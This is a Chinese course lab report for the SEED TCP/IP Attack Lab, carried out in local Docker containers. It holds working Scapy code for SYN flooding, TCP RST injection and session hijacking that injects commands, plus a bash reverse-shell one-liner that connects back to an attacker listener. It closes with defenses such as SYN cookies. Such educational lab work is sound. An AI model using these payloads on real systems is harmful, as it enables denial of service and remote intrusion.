# Lab 12 — TCP/IP Attacks (TCP/IP 攻击)

> 课程实验 12 · SEED TCP/IP Attack Lab
> 环境：SEED Ubuntu 20.04 虚拟机 + Docker 四容器（attacker / victim / user1 / user2），全部在 VM 内部 `10.9.0.0/24` 网络。

## 实验目标

- 理解 TCP 三次握手、半开连接队列、序列号/确认号与 RST 的作用；
- 完成四类攻击：
  1. SYN 泛洪（DoS）与 SYN cookie 防护对比；
  2. TCP RST 连接重置；
  3. TCP 会话劫持（命令注入）；
  4. 通过会话劫持建立反向 shell；
- 分析 Ubuntu 的 SYN cookie、序列号随机化等防护机制。

## 实验环境

| 主机 | IP | 角色 |
|------|----|------|
| attacker | `10.9.0.1` | 攻击机（host 模式，可嗅探全部容器流量） |
| victim | `10.9.0.5` | 受害服务器（telnet 服务，privileged，关闭 SYN cookie） |
| user1 | `10.9.0.6` | 客户端（建立 telnet 会话） |
| user2 | `10.9.0.7` | 备用客户端（测试泛洪成功率、RST/劫持） |

容器内均有 `seed` 账户，口令 `dees`。

启动方式（在 `Labsetup` 目录）：

```bash
dcbuild
dcup        # 前台运行，不要 Ctrl+C
dockps      # 另开终端确认容器
```

进入容器：

```bash
docksh <容器ID前几位>
```

> `Labsetup.zip` 与缓冲区溢出实验的包不是同一个，不能混用。若 `dcup` 报 `Address already in use`，先清理旧容器与 `net-10.9.0.0` 网络。

## 关键文件

| 文件 | 对应任务 | 说明 |
|------|----------|------|
| [`code/synflood.py`](code/synflood.py) | 任务 1 | 伪造源 IP/端口/序号的 SYN 泛洪 |
| [`code/rst.py`](code/rst.py) | 任务 2 | 手工构造 RST（固定端口与 seq，需按抓包修改） |
| [`code/rst_auto.py`](code/rst_auto.py) | 任务 2（可选） | 嗅探到客户端报文后立即计算 seq 并发送 RST |
| [`code/hijack.py`](code/hijack.py) | 任务 3 | 嗅探后注入 `id > /tmp/id.txt` 等命令 |
| [`code/reverseshell.py`](code/reverseshell.py) | 任务 4 | 注入反向 shell 命令，回连 `10.9.0.1:9090` |
| [`docs/TCP_Attacks.pdf`](docs/TCP_Attacks.pdf) | — | SEED 官方 TCP/IP Attack Lab（英文） |
| [`docs/实验要求-12-TCP攻击实验.docx`](docs/实验要求-12-TCP攻击实验.docx) | — | 课程实验要求 |
| [`docs/Labsetup.zip`](docs/Labsetup.zip) | — | 四容器实验环境 |
| [`docs/walkthrough.md`](docs/walkthrough.md) | — | 逐步操作指南（含基线检查、常见问题） |

## 任务与结果

### 任务 1：SYN 泛洪与 SYN cookie

**观察基线（victim）**：

```bash
sysctl net.ipv4.tcp_max_syn_backlog
ss -n state syn-recv sport = :23 | wc -l
sysctl -a | grep syncookies
```

**攻击（attacker）**：

```bash
python3 synflood.py
```

`synflood.py` 循环发送随机源 IP、随机源端口、随机序号的 SYN：

```python
ip = IP(dst="10.9.0.5")
tcp = TCP(dport=23, flags='S')
pkt = ip / tcp

while True:
    pkt[IP].src = str(IPv4Address(getrandbits(32)))
    pkt[TCP].sport = getrandbits(16)
    pkt[TCP].seq = getrandbits(32)
    send(pkt, verbose=0)
```

**结果**：

- 半开连接队列被占满，`SYN_RECV` 计数接近上限，正常客户端连接 telnet 时停在 `Trying...` 或超时；
- 单实例攻击时，内核会不断释放超时槽位，队列维持在一个较低水平；提高成功率的方法：
  1. 并行运行多个实例，让释放出的槽位立刻被新 SYN 占满；
  2. 把 victim 的 `tcp_max_syn_backlog` 调小（如 80）；
- 开启 SYN cookie 后：

  ```bash
  sysctl -w net.ipv4.tcp_syncookies=1
  ```

  `SYN_RECV` 计数仍然很高，但 telnet 可以正常建立连接并登录，说明 SYN cookie 不再为每个半开连接分配队列槽位，而是把状态编码进 SYN+ACK 的序列号。

**注意**：

- 曾经成功连接过 victim 的客户端会被 `tcp_metrics` 缓存，可能绕过泛洪影响；测试前应清理缓存，并使用“干净”的 user2；
- “登录失败/超时”不等于攻击成功，要看客户端是否停在 `Trying`/`Connection timed out`，以及 victim 的 `SYN_RECV` 是否达到容量上限。

### 任务 2：TCP RST 攻击

用 Scapy 构造 RST：

```python
ip = IP(src=CLIENT, dst=SERVER)
tcp = TCP(sport=SPORT, dport=23, flags="R", seq=SEQ)
send(ip / tcp, verbose=0)
```

关键参数：

- `src` 必须与发起 telnet 的客户端一致；
- `sport` 是客户端端口；
- `seq` 是客户端下一个序列号（抓包中的 `Next sequence number`，或 `seq + len(payload)`）。

**结果**：

- 手工填写固定端口/seq 的 `rst.py` 容易因会话变化而失败；
- 改用 `rst_auto.py`：嗅探客户端→服务器的报文，立即用 `seq + len(payload)` 计算新 seq 并发送 RST，成功率明显更高；
- RST 发出后，telnet 连接被切断。

**踩坑**：

- 抓包来自 user2（`10.9.0.7`），但手工 RST 里写了 user1 的地址，源 IP 与会话对不上，服务器不接受；
- 手工填写的 seq 容易过期，必须用“嗅探后立即发送”的自动脚本；
- victim 上可能还有上一阶段启动的泛洪进程在跑，先清理再抓包。

### 任务 3：TCP 会话劫持

把 RST 的 `flags` 改为 `PA`，并在 TCP 后携带命令：

```python
send(IP(src=CLIENT, dst=SERVER) /
     TCP(sport=sport, dport=23, flags="PA", seq=seq, ack=ack) / CMD,
     verbose=0)
```

命令示例：

```text
touch /tmp/hijacked
id > /tmp/id.txt
```

**结果**：

- 嗅探到客户端报文后立即注入，victim 上生成 `/tmp/id.txt`；
- `id` 输出显示命令以 telnet 登录用户的身份执行。

### 任务 4：反向 shell

攻击机监听：

```bash
nc -lnv 9090
```

注入命令：

```bash
/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

**结果**：

- victim 主动连接 `10.9.0.1:9090`；
- `nc` 窗口出现 victim 的 shell 提示符，可执行 `id`、`ip addr` 等命令；
- 反向 shell 的意义：即使 victim 在 NAT/防火墙后，也能主动回连攻击机。

## 关键原理

- **SYN 泛洪**：伪造源地址持续发送 SYN，占满半开连接队列，正常客户端无法完成三次握手；
- **SYN cookie**：服务器不保存半开连接状态，而是把状态编码进 SYN+ACK 的序列号；收到合法 ACK 后再重建连接；
- **RST 攻击**：任何一端收到序列号落在接收窗口内的 RST，都会立即关闭连接；
- **会话劫持**：嗅探已建立的连接，伪造源 IP/端口/序列号/确认号，注入携带数据的报文；
- **反向 shell**：让受害主机主动连接攻击机，绕过入站限制。

## 防御与思考

1. **SYN cookie**：在遭受泛洪时启用，避免半开连接队列耗尽；
2. **增大 `tcp_max_syn_backlog`**、启用 SYN 代理/防火墙半开连接保护；
3. **序列号随机化**：Linux 默认使用加密安全的 ISN 生成，增加猜测难度；
4. **加密协议**：用 SSH/TLS 替代 telnet/HTTP，防止窃听与注入；
5. **入口过滤**：ISP/边界设备启用 BCP 38（uRPF），阻止伪造源 IP；
6. **IDS/IPS**：检测大量 SYN、异常 RST、重复 seq/ack、会话中突然出现的新载荷；
7. **网络分段**：限制关键服务器与不可信网络的直接通信。

## 安全说明

本实验在 SEED Ubuntu 20.04 虚拟机的 Docker 内网中完成，攻击机、victim、user1、user2 均为课程提供的本地容器，未对任何真实网络或第三方主机发起 SYN 泛洪、RST 或会话劫持。
